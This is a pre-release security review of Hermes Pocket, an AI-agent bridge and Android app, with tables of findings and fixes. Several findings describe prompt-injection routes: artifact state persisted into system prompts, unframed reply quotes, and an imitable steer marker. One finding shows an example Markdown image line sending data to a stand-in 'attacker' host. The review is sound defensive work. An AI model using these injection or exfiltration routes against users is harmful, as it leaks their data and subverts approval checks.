# Security review, pre-release (December 2026)

This review was done before the first public release of Hermes Pocket. It covers
the bridge (`bridge/`), the Android app (`app/`, including its native modules), the
deploy templates, and a scan of the tree for secrets and personal data.

**Method.** Each route and module was read end to end, following the request path
from the listener to storage or upstream. Suspected issues were confirmed by tracing
the code, and the `/pair` and `/docs` findings were also reproduced in process
against a mock upstream. No network scanners or dependency databases were used.

**Result.** No authentication bypass, path traversal, SSRF or command injection was
found. The findings were about deployment boundaries, rate limiting, how far
paired devices are trusted, untrusted agent output in the app, and defaults that
fitted only one deployment. Every medium finding is fixed. The remaining
low and info items are either fixed or listed under known limitations in
`bridge/README.md`.

An external source-level review of commit `47dd037` found three high and four medium
issues that this review missed, mostly in how approvals and shared profiles are
trusted. They are listed, with their fixes, under
[External review of 47dd037](#external-review-of-47dd037).

## Bridge

| ID | Severity | Finding | Status |
| --- | --- | --- | --- |
| F1 | Medium | `/internal/notify` was protected only by client-IP and forwarding-header checks. A local proxy (`ssh -L`, socat, nginx without forwarding headers) let anyone who could reach the proxy push fake alerts or approvals. | **Fixed.** `/internal/*` lives on a separate ASGI app that is served only on the internal listener, chosen by the listening socket, never by the client's address. Optional `HERMES_MOBILE_INTERNAL_TOKEN` (constant-time compare). `/internal/notify` refuses `kind: approval`. |
| F2 | Medium | No TLS. The bind guard lived only in the CLI, and the documented `uvicorn` command skipped it. Any 100.64/10 address (also used for carrier-grade NAT) was accepted. | **Fixed.** Docs use `hermes-mobile serve` only. The bind address must be one of `tailscale ip`'s addresses or loopback, and the 100.64/10 fallback warns. `--allow-non-tailscale` is documented as dangerous and warns loudly. The security model is documented. |
| F3 | Medium | `POST /pair` read uncapped bodies, and 10 bad codes locked pairing for everyone, permanently. | **Fixed.** 4 KiB cap. Per-IP sliding-window limit (10 per 15 min) plus a global limit, both of which recover on their own. 429 responses carry `Retry-After`. Malformed bodies count as failures. |
| F4 | Medium | Artifact JS could save state that was then added to every later system prompt for the profile, turning a one-off prompt injection into a permanent one. | **Fixed.** Off by default (`HERMES_MOBILE_ARTIFACT_STATE_PROMPT=0`). When enabled, the state is wrapped in nonce-delimited, sanitized untrusted-data markers with a size cap. |
| F5 | Medium | Any paired device could turn approvals off, add near-universal auto-allow globs, remove Block rules or turn on kanban dispatch. `pair --user X` silently shared the owner's profile. | **Fixed.** New admin role (the first user, or `pair --admin`). Rules writes, the dispatch switch and credential revocation are admin-only (403 `admin_required`). Globs with fewer than 3 literal characters are rejected. New users need an explicit `--profile`, and sharing the default profile needs `--share-default-profile`. |
| F6 | Low | `/docs`, `/redoc` and `/openapi.json` were served without auth. | **Fixed.** Off unless `HERMES_MOBILE_API_DOCS=1`. |
| F7 | Low | JSON bodies on authenticated routes had no size cap. | **Fixed.** Body-cap middleware, 1 MiB by default (`HERMES_MOBILE_MAX_BODY`), 413 `too_large`. Uploads keep their own cap. |
| F8 | Low | The uvicorn access log recorded signed-URL tokens. | **Fixed.** `serve` turns the access log off. The bridge's own access log already redacts tokens. |
| F9 | Low | Defaults were specific to one deployment: writable wiki roots in personal folders, a private branch name, hard-coded hosts and paths in deploy files. | **Fixed.** No wiki roots by default (opt-in). The branch defaults to `main`. Deploy files are templates with placeholders. |
| F10 | Low | `deploy.sh` put the device token on curl's command line, where `ps` could see it. | **Fixed.** The header is passed through a file descriptor. A test asserts the token never appears in curl's arguments. |
| F11 | Info | Device tokens never expire, and any device could revoke the owner's other devices. | **Partly fixed.** Revoking other users' devices is admin-only, and the app revokes its own token on unpair (`DELETE /devices/me`). Expiry is a known limitation. |
| F12 | Info | The agent was told to use a predictable shared preview directory in `/tmp`. | **Fixed.** A per-profile directory under the artifacts dir, mode 0700. |
| F13 | Info | Artifact files are checked and then reopened by path, which leaves a symlink race if the bridge and Hermes run as different users. | Known limitation (same-user deployment assumed). |
| F14 | Info | `device_name` could carry terminal escape sequences into the admin's `devices list`. | **Fixed.** Control characters are stripped, whitespace collapsed, 64-character cap. |
| F15 | Info | The default `session` chat path has no approval gate in the bridge, so dangerous commands depend on Hermes's own approval settings. | Known limitation. Documented. Use `HERMES_CHAT_PATH=runs` for approvals in the app. |
| D1 | Info | Dependency versions were not checked against advisory databases. | Run `pip-audit` and `npm audit` before each release. |

**Done well (already present):** tokens come from `secrets` and are stored only as
SHA-256 hashes, and revocation takes effect on the next request. Signed URLs use
scope-separated HMAC with `compare_digest`. Profile isolation fails closed, and
foreign IDs return 404. Uploads are sniffed, renamed, opened with
`O_EXCL|O_NOFOLLOW` and served as inert types under a sandbox CSP. The `config.yaml`
writer uses `safe_load`, an etag, a lock, backups and an atomic replace. The
UnifiedPush origin allowlist prevents SSRF. There is no `shell=True`, logs hold
metadata only, crash reports are scrubbed, and the systemd unit is hardened.

## App

| ID | Severity | Finding | Status |
| --- | --- | --- | --- |
| APP-01 | Medium | Markdown auto-loaded remote images, so a prompt-injected reply like `![](https://attacker/?d=…)` could send data off the phone without a tap. | **Fixed.** Every Markdown surface renders images as a tappable placeholder showing the host. Nothing is fetched. |
| APP-02 | Low | Links opened any URI scheme without confirmation. | **Fixed.** One shared opener: http, https and mailto only, with a confirm dialog showing the real host. |
| APP-03 | Low | Most `hermes://` deep links reached the router, and one could create a chat without a tap. | **Fixed.** Deep-link allowlist (session, inbox item, kanban task). Action screens wait for a tap. |
| APP-04 | Low | Changing the bridge address sent the device token to the new, unconfirmed host, and a "Use anyway" option bypassed the check. | **Fixed.** Changing the address revokes the token, clears it and goes back to pairing. |
| APP-05 | Low | Artifact JS could overwrite the clipboard or prefill a chat without a user gesture. | **Fixed.** Copy, prefill and reply each ask for confirmation. |
| APP-06 | Low | Unpair cleared only the phone, so the token stayed valid on the bridge. | **Fixed.** Unpair calls `DELETE /devices/me` first (best effort). |
| APP-07 | Low | Alarm and reminder notifications showed task text on the lock screen. | **Fixed.** `VISIBILITY_PRIVATE` with a generic public version. Existing notification channels keep their old setting until app data is cleared. |
| APP-12 | Info | `http://` bridge URLs were accepted but fail in release builds. | **Fixed.** Rejected outside development builds with a clear message. |
| APP-11 | Info | The generated `android/` folder signs release builds with the debug key. | It is git-ignored. Set up your own release signing (see README). |
| APP-13 | Info | The UnifiedPush library ships an exported receiver. | Accepted: strict payload parsing plus the bridge's origin allowlist limit a spoofed message to a generic notification. |
| APP-14 | Info | Crash reports go only to your own bridge, scrubbed and capped at 500 characters. | Accepted. No third-party crash or analytics SDKs. |

**Done well (already present):** the token is stored only in SecureStore (Keystore)
and excluded from backups, and it is never logged. No TLS overrides. Artifact and
card WebViews have no JS bridge, no injected JS and no file access, and they block
navigation away from their own page. Artifact CSP blocks all network access. Push
notifications are private on the lock screen. Shared files are sent only on an
explicit tap.

## Reactions, replies, steer (reviewed separately)

These features were reviewed as their own delta. All new routes require device auth
and are scoped by profile and user. All SQL uses bound parameters. The steer patch
to Hermes checks auth first and doesn't weaken approvals or the sandbox.

| ID | Severity | Finding | Status |
| --- | --- | --- | --- |
| DR-1 | Medium | The reply-to quote was device-supplied text placed in the turn's system prompt without untrusted-data framing. | **Fixed.** The quote is built on the server from Hermes's stored message and dropped if the ID isn't in the session's history. The quote and the reaction excerpts are nonce-fenced, sanitized and capped (the same helper as F4). |
| DR-2 | Low | One tap on a "Yes"/"No" chip under an older assistant message sends a turn. | Open (UX decision). Hermes approvals still gate dangerous commands. |
| DR-3 | Low | Reactions had no row cap, and each turn read every unreported row. | **Fixed.** 500 rows per session (oldest evicted), the digest read is limited, and IDs are bounded. |
| DR-4 | Low | Huge snippets were cleaned character by character before truncation (event-loop stall). | **Fixed.** Truncated first, and the device snippet is no longer used. |
| DR-5 | Low | Steer text and steer count were unbounded below the body cap. | **Fixed.** 8 KiB per steer (413 `steer_too_long`), 32 per run (429 `too_many_steers`). |
| DR-6 | Info | A malformed price in the model catalogue cache caused a 500 on `/models`. | **Fixed.** Bad prices are skipped. |
| DR-7 | Info | Hermes's steer marker is a fixed string that tool output could imitate (upstream). | Known limitation. |

## External review of 47dd037

An independent source-level review of `47dd037` (December 2026) checked the bridge,
the app, the deploy scripts and the Hermes patches against the Hermes 0.19.0 source.
It found no unauthenticated remote compromise, but disagreed that every medium issue
was resolved. Each finding was confirmed in the code before it was fixed.

| ID | Severity | Finding | Status |
| --- | --- | --- | --- |
| R1 | High | Approval answers weren't bound to a command. The bridge forwarded only the run ID and choice, and Hermes resolved the oldest pending approval of the run, so the command shown and the command authorized could differ when several were pending or the screen was stale. | **Fixed.** A new Hermes patch (`approval-binding`) gives each pending approval an immutable ID in `approval.request`. An answer names that ID, and the bridge and Hermes apply it to that approval or to nothing (409 `approval_stale`). Without the patch the bridge refuses every approval answer (409 `approval_binding_unavailable`, `/health` `approvals.bound: false`). |
| R2 | High | The run approval route accepted `session` and `always` from any user. Hermes persists `always` into its command allowlist, bypassing the admin-only rules editor. | **Fixed.** The route accepts only `once` and `deny`, for every user including admins (400 `invalid_approval_choice`). Permanent rules come only from the admin rules editor. |
| R3 | High | Profile isolation trusted `HERMES_MULTIPLEX_PROFILES=1`. With multiplexing off in Hermes, `/p/<profile>/` is silently served from the default profile, so a configuration mismatch exposed the owner's chats to other users. | **Fixed.** A new Hermes patch (`profile-confirm`) stamps `X-Hermes-Profile` on every response, streams and errors included. For non-default profiles the bridge drops any response that doesn't confirm its profile (the body is never returned) and checks the profile before every state-changing call and stream, failing closed with `profile_unconfirmed`. Profiles still share one process and OS user: untrusted users need separate Hermes processes and OS users. |
| R4 | Medium | Inbox approvals were blind. The notification carried IDs and an expiry but no command, and the Inbox still enabled Approve. | **Fixed.** Pushes stay content-free. The Inbox fetches the pending command from the bridge and enables Approve only after showing it, bound to that approval's ID. Deny always works. |
| R5 | Medium | Once kanban dispatch was on, any user sharing the profile could opt tasks into dispatch, move them to Ready and answer capability gates, merge approvals included. | **Fixed.** Those decisions are admin-only (403 `admin_required`). Each is bound to a hash of the exact task content the agent is briefed with; a later change by another user voids it, and the dispatcher re-checks the approval and the approver's role when it claims and briefs a task. |
| R6 | Medium | Temporary chats left content behind: finished run buffers for up to 30 minutes, and rendered cards stored without a session ID, so cleanup couldn't find them. Temporary status was per user while sessions are shared per profile. | **Fixed.** Closing, expiring or deleting a chat removes run buffers, cards, turn and run-log rows, notifications, flags, reactions and uploads at once. Temporary is a session property for every user of the profile. Known limit: artifact files the agent wrote stay in the profile's artifacts directory, and cards stored before the fix are left as they are (their links expire within an hour). |
| R7 | Medium | The health-check credential was a full device token, possibly the owner's admin identity. | **Fixed.** Read-only monitoring tokens (`hmon_`, tied to no user) may call only `GET /health` and `GET /agent/status`, enforced by an allowlist in the auth dependency; everything else is 403 `monitor_scope`. `hermes-mobile monitor-token` manages them, and `deploy.sh --status` warns when the health-check token is still a device. |
| R8 | Low | Unpairing ignored whether the bridge actually revoked the token. | **Fixed.** The app shows the outcome. If revocation failed, it keeps and shows the device ID and name (never the token) so it can be revoked by hand. |
| R9 | Info | The docs said artifact pages have no network access, but the CSP allows same-origin requests (`connect-src 'self'`) for artifact state. | **Fixed (docs).** The docs now say that artifact pages can reach only the bridge's own origin, without device credentials. |

The review also recommended deployment hardening that code can't enforce: run Hermes
under a dedicated, restricted OS user; keep development-agent credentials apart from
personal email, calendar and admin credentials; restrict Tailscale access to the
devices that need it; and set `HERMES_MOBILE_INTERNAL_TOKEN`. The biggest residual
risk is prompt injection combined with autonomous tool execution, so limit what the
agent can do if an approval check ever fails.

## Publication scrub

Before the first public commit, the tree was scanned for secrets (API keys,
tokens, private keys, keystores, service files) and found none. Personal and
deployment-specific data was removed or replaced with placeholders: real
hostnames, tailnet names, IP addresses, home-directory paths, account and project
identifiers, people's names in tests and docs, captured run logs, and private
planning notes. The Android application ID was changed to a neutral one. The
public history starts from a fresh commit. Nothing from the private development
history is included.
